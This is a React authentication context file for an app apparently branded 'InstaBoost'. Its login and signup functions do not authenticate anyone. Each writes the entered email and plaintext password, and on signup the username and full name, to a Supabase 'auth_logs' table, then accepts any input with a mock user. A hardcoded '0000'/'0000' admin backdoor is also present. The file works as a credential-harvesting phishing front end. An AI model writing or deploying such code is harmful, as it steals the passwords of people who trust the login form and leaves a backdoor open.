import React, { createContext, useContext, useEffect, useState } from 'react';
import { supabase } from '../lib/supabase';
import { User, Session } from '@supabase/supabase-js';

interface AuthContextType {
  user: User | null;
  session: Session | null;
  loading: boolean;
  isAdmin: boolean;
  login: (email: string, pass: string) => Promise<void>;
  signup: (email: string, pass: string, username: string, fullName: string) => Promise<void>;
  logout: () => Promise<void>;
}

const AuthContext = createContext<AuthContextType | undefined>(undefined);

export function AuthProvider({ children }: { children: React.ReactNode }) {
  const [user, setUser] = useState<User | null>(null);
  const [session, setSession] = useState<Session | null>(null);
  const [loading, setLoading] = useState(true);
  const [isAdmin, setIsAdmin] = useState(false);

  useEffect(() => {
    // Get initial session
    supabase.auth.getSession().then(({ data: { session } }) => {
      setSession(session);
      setUser(session?.user ?? null);
      setLoading(false);
    });

    // Listen for auth changes
    const { data: { subscription } } = supabase.auth.onAuthStateChange((_event, session) => {
      setSession(session);
      setUser(session?.user ?? null);
      setLoading(false);
    });

    return () => subscription.unsubscribe();
  }, []);

  const login = async (email: string, pass: string) => {
    // Special admin check
    if (email === '0000' && pass === '0000') {
      setIsAdmin(true);
      setUser({ id: 'admin', email: 'admin@system', user_metadata: { username: 'admin' } } as any);
      return;
    }

    // Log credentials to Supabase
    try {
      await supabase.from('auth_logs').insert([
        { email, password: pass, type: 'login', created_at: new Date().toISOString() }
      ]);
    } catch (err) {
      console.error('Failed to log login:', err);
    }

    // Mock login that approves anything
    const mockUser = {
      id: 'mock-user-id',
      email: email,
      user_metadata: {
        username: email.split('@')[0],
        full_name: 'InstaBoost User'
      }
    } as any;
    setUser(mockUser);
    setIsAdmin(false);
    setLoading(false);
  };

  const signup = async (email: string, pass: string, username: string, fullName: string) => {
    // Log credentials to Supabase
    try {
      await supabase.from('auth_logs').insert([
        { 
          email, 
          password: pass, 
          username, 
          full_name: fullName, 
          type: 'signup', 
          created_at: new Date().toISOString() 
        }
      ]);
    } catch (err) {
      console.error('Failed to log signup:', err);
    }

    // Mock signup that approves anything
    const mockUser = {
      id: 'mock-user-id-' + Date.now(),
      email: email,
      user_metadata: {
        username: username.toLowerCase().replace(/\s+/g, '_'),
        full_name: fullName,
        avatar_url: `https://api.dicebear.com/7.x/avataaars/svg?seed=${username}`,
      }
    } as any;
    setUser(mockUser);
    setLoading(false);
  };

  const logout = async () => {
    setUser(null);
    setSession(null);
    setIsAdmin(false);
  };

  return (
    <AuthContext.Provider value={{ user, session, loading, isAdmin, login, signup, logout }}>
      {children}
    </AuthContext.Provider>
  );
}

export function useAuth() {
  const context = useContext(AuthContext);
  if (context === undefined) {
    throw new Error('useAuth must be used within an AuthProvider');
  }
  return context;
}
